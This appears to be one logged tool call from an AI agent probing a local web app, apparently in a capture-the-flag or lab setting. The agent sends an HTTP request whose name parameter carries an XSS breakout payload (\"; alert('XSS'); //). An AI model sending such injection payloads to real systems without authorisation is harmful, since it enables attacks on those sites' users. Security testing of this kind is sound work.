# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 测试双引号逃逸：若模板用双引号包裹输入，" 可提前闭合字符串并追加任意JS代码

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, KEY TEST: if the server uses 'this.name = \"{}\"' (double-quote string), then a double-quote in input breaks out and subsequent code executes. Success = response DIFFERS from standard TypeError. Failure = same TypeError means string injection doesn't apply.","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\"; alert('XSS'); //","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32801/page"},"human_readable_thought":"测试双引号逃逸：若模板用双引号包裹输入，\" 可提前闭合字符串并追加任意JS代码","identifier":"check_quoted_eval_breakout"}
```

